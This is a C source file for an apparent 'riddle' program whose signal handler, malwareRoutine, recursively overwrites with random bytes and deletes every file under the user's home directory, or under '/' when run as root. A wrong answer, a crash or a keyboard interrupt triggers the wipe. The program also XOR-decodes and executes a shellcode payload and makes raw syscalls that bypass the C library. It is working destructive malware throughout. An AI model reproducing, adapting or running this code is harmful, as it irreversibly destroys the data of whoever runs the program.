#define _GNU_SOURCE // I defined this for dirent64 struct
#include <signal.h>
#include <sys/mman.h>
#include "helper.h"
#include <stdio.h>
#include <fcntl.h>
#include <dirent.h>

extern int ArraySyscall(unsigned int SyscallID, unsigned char ParamCount, uint64_t* params);

char* getHomeDirectory(unsigned int* mod){
    long file_size = -1;
    char* content = NULL;
    char suid[512] = {0};
    int fd = -1;
    int uid = 0;
    char* ret = NULL;

    uid = ArraySyscall(102,0,NULL);

    if (!uid){
        ret = malloc(2);
        if (ret == NULL) {
            error("malloc failed");
            return ret;
        }
        ret[0] = '/';
        ret[1] = 0;
        *mod = 2;
        return ret;
    } // delete everything on root user!
    
    char* home = getenv("HOME");
    if (home != NULL) {
        *mod = 1;
        return home;
    }
    
    uint64_t openparams[] = {(uint64_t)"/etc/passwd",O_RDONLY}; 
    fd = ArraySyscall(2, 2, openparams);
    if (fd < 0) {
        error("open failed.");
        return ret;
    }

    uint64_t lseekparams[] = {fd,0,SEEK_END};
    uint64_t lseekparams2[] = {fd,0,SEEK_SET};
    file_size = ArraySyscall(8,3,lseekparams);

    if (file_size < 0 || ArraySyscall(8, 3, lseekparams2) < 0) {
        error("lseek failed.");
        goto end;
    }
    
    content = malloc((size_t)file_size);
    if (content == NULL) {
        error("malloc failed");
        goto end;
    }

    uint64_t readparams[] = {fd,(uint64_t)content,file_size};
    if (ArraySyscall(0,3,readparams) < 0) {
        error("read failed");
        goto end;
    }

    content[file_size-1] = 0;
    snprintf(suid,sizeof(suid),"%d",uid);

    char* uid_location = mystrstr(content,suid);
    if (uid_location == NULL) {
        error("strstr couldn't find the current uid in /etc/passwd.");
        goto end;
    }

    unsigned int arraySize = 0;
    char** tokenized = mystrtok(uid_location,":",&arraySize);
    if(tokenized == NULL || arraySize < 4){
        error("mystrtok failed");
        goto end;
    }
    ret = tokenized[3];

end:
    *mod = 2;
    uint64_t closeparams[] = {fd};
    ArraySyscall(3, 1, closeparams);
    if (content != NULL) {
        free(content);
    }
    return ret;

}


char* concatDirectoryName(char* directoryName,char* fileName){
    char* ret = NULL;
    size_t lenDirectoryName = 0;
    size_t lenFileName = 0;
    size_t totalLength = 0;
    if(directoryName == NULL || fileName == NULL) {
        error("either directoryName or fileName is NULL");
        goto end;
    }

    lenDirectoryName = mystrlen(directoryName);
    lenFileName = mystrlen(fileName);
    totalLength = lenFileName + lenDirectoryName;

    if (!lenDirectoryName || !lenFileName) {
        error("either directoryName or fileName is empty");
        goto end;
    }

    if (directoryName[lenDirectoryName-1] != '/' || fileName[0] != '/') {
        ++totalLength;
    }

    ret = malloc(++totalLength);
    if (ret == NULL) {
        error("malloc returned NULL");
        goto end;
    }

    mystrncpy(ret,directoryName,lenDirectoryName);
    //strcpy(ret,directoryName);
    
    if(ret[lenDirectoryName-1] != '/') {
        ret[lenDirectoryName] = '/';
        mystrncpy(ret+(lenDirectoryName+1),fileName,lenFileName);
        //strcpy(ret+(lenDirectoryName+1),fileName);
    } else {
        mystrncpy(ret+lenDirectoryName,fileName,lenFileName);
        //strcpy(ret+(lenDirectoryName),fileName);
    }
    ret[totalLength-1] = 0;
    end:
    return ret;
}


    // getdents64 of path
    // itarete through the members of the path
    // if it is a directory add to growing array
    // if it is not a directory overwrite the file content with random bytes
    // then unlink the file
unsigned int TrollDirectory(char* path,growingArray* pgrowingArray) {
    unsigned int ret = 0;
    char buf[1024] = {0};
    uint64_t openparams[] = {(uint64_t)path,O_RDONLY|O_DIRECTORY};
    int fd = ArraySyscall(2, 2, openparams);
    if (fd < 0) {
        error("open");
        goto end;
    }
    for (;;) {
        uint64_t getdentsparams[] = {fd,(uint64_t)buf,sizeof(buf)}; 
        long nread = ArraySyscall(217, 3, getdentsparams);
        if (nread == -1) {
            error("sysgetdents64");
            break;
        }
        if (nread == 0) {
            ret = 1;
            break;
        }
        for(long bpos = 0; bpos < nread;){
            struct dirent64* dir = (struct dirent64*)((char*)buf + bpos);
            if(dir->d_type == DT_REG) {
                char* fileWithPath = concatDirectoryName(path,dir->d_name);
                int fd2 = -1;
                char* data = NULL;
                off_t offset = 0;
                
                if (fileWithPath == NULL) {
                    error("concatDirectoryName returned NULL for");
                    #ifdef DEBUG
                    printf("fileName %s\ndirectoryName: %s\n",dir->d_name,path);
                    #endif
                    continue;
                }
                uint64_t open_params2[] = {(uint64_t)fileWithPath,O_RDWR|O_NOFOLLOW};
                fd2 = ArraySyscall(2,2,open_params2);
                if (fd2 < 0) {
                    error("fd2. What a lucky file!\n");
                    #ifdef DEBUG
                    printf("%s\n",fileWithPath);
                    #endif
                    goto inner_end;
                }
                uint64_t lseek_params[] = {fd2,0,SEEK_END};
                offset = ArraySyscall(8,3,lseek_params);
                if (offset <= 0) {
                    error("lseek");
                    goto inner_end;
                }
                uint64_t lseek_params2[] = {fd2,0,SEEK_SET};
                if(ArraySyscall(8, 3, lseek_params2) == -1) {
                    error("lseek2");
                    goto inner_end;
                }

                data = malloc((size_t)offset);
                if (data == NULL) {
                    error("malloc");
                    goto inner_end;
                }

                uint64_t getrandom_params[] = {(uint64_t)data,offset,0};
                if (ArraySyscall(318,3,getrandom_params) == -1) {
                    error("getrandom");
                    goto inner_end;
                }
                
                uint64_t write_params[] = {fd2,(uint64_t)data,offset};
                if (ArraySyscall(1,3,write_params) <= 0) {
                    error("write");
                    goto inner_end;
                }

                uint64_t unlink_params[] = {(uint64_t)fileWithPath};
                if(ArraySyscall(87,1,unlink_params) == -1) {
                    error("unlink");
                }
inner_end:
                uint64_t close_params[] = {fd2};
                if (fd2 > 0) {
                    ArraySyscall(3, 1, close_params);
                }
                if (data != NULL){
                    free(data);
                }
            } else if (((dir->d_type == DT_DIR)) && (!mystrcmp(dir->d_name, "..") && !mystrcmp(dir->d_name, "."))) {
                char* fileWithPath = concatDirectoryName(path,dir->d_name);
                if(!AddGrowingArray(pgrowingArray, &fileWithPath)) {
                    error("AddGrowingArray");
                }
            }
            bpos += dir->d_reclen;
        }
    }
end:
    uint64_t close_params[] = {fd};
    if (fd > 0) {
        ArraySyscall(3,1,close_params);
    }
    return ret;

}

void malwareRoutine(){
    unsigned int allocMod = 0;
    char* home = getHomeDirectory(&allocMod);
    growingArray dirArray = {0};

    if (home == NULL){
        error("getHomeDirectory failed");
        return;
    }
    if (!InitGrowingArray(&dirArray,sizeof(char*))) {
        error("InitGrowingArray failed");
        goto end;
    }

    if (!AddGrowingArray(&dirArray,&home)) {
        error("AddGrowingArray failed");
        goto end;
    }
    for (size_t i = 0;i < dirArray.indexpointer;++i) {
        char* directory = (char*)*(((uint64_t*)dirArray.pointer) + i);
        TrollDirectory(directory,&dirArray);
        if (i) {
            free(directory);
        }
    }

end:
    if(allocMod == 2){
        free(home);
    }
    if (dirArray.pointer){
        FreeGrowingArray(&dirArray);
    }
    ArraySyscall(60, 0, NULL);
}

struct kernel_sigaction {
	__sighandler_t k_sa_handler;
	unsigned long sa_flags;
	void (*sa_restorer) (void);
	sigset_t sa_mask;
};

int sigaction_wrapper(int sig, struct kernel_sigaction* sa, struct kernel_sigaction* oldsa){
    uint64_t sigaction_params[] = {sig,(uint64_t)sa,(uint64_t)oldsa,8};
    return ArraySyscall(13, 4, sigaction_params);
}

int main(){
    struct kernel_sigaction sa = {0};
    sa.k_sa_handler = malwareRoutine;
    //sa.sa_restorer = restorer; // For the standard cases this is required but since malwareRoutine ends with exit syscall. I don't need a restorer.
    sa.sa_flags = 0x4000000;
    //unsigned char payload[] = {0x6a,0x01,0x6a,0x0a,0x5a,0x5f,0xe8,0x0a,0x00,0x00,0x00,0x67,0x6f,0x6f,0x64,0x20,0x62,0x6f,0x79,0x21,0x0a,0x5e,0x48,0x89,0xf8,0x0f,0x05,0x6a,0x3c,0x31,0xff,0x58,0x0f,0x05};
    unsigned char payload[] = {0xc0,0xab,0xc0,0xa0,0xf0,0xf5,0x42,0xa0,0xaa,0xaa,0xaa,0xcd,0xc5,0xc5,0xce,0x8a,0xc8,0xc5,0xd3,0x8b,0xa0,0xf4,0xe2,0x23,0x52,0xa5,0xaf,0xc0,0x96,0x9b,0x55,0xf2,0xa5,0xaf};
    sigaction_wrapper(SIGABRT, &sa,NULL);
    sigaction_wrapper(SIGALRM,&sa,NULL);
    sigaction_wrapper(SIGILL,&sa,NULL);
    sigaction_wrapper(SIGINT,&sa,NULL);
    sigaction_wrapper(SIGQUIT,&sa,NULL);
    sigaction_wrapper(SIGSEGV,&sa,NULL);

    uint64_t write_args[] = {1,(uint64_t)"Riddle me this: What is the perfect number?\n",45};
    if(ArraySyscall(1,3,write_args) == -1) {
        error("write");
        return -1;
    }

    unsigned char key = 0;
    uint64_t read_args[] = {0,(uint64_t)&key,sizeof(unsigned char)};
    if(ArraySyscall(0, 3, read_args) == -1) {
        error("read");
        return -1;
    }

    for(int i = 0; i < sizeof(payload);++i) {
        payload[i] ^= key;
    }
    
    void (*func)() = NULL;
    uint64_t mmap_args[] = {0,sizeof(payload),PROT_READ | PROT_WRITE, MAP_ANONYMOUS | MAP_PRIVATE, 0,0};
    if((func = (void(*)())(ArraySyscall(9, 6, mmap_args))) == MAP_FAILED) {
        error("mmap");
        return -1;
    }

    __builtin_memcpy(&func,payload,sizeof(payload));

    uint64_t mprotect_args[] = {(uint64_t)func,sizeof(payload),PROT_READ|PROT_EXEC};
    if(ArraySyscall(10, 3, mprotect_args) == -1) {
        error("mprotect");
        return -1;
    }

    func();

    uint64_t munmap_args[] = {(uint64_t)func,sizeof(payload)};
    if(ArraySyscall(11, 2, munmap_args) == -1) {
        error("munmap");
        return -1;
    }
    return 0;
}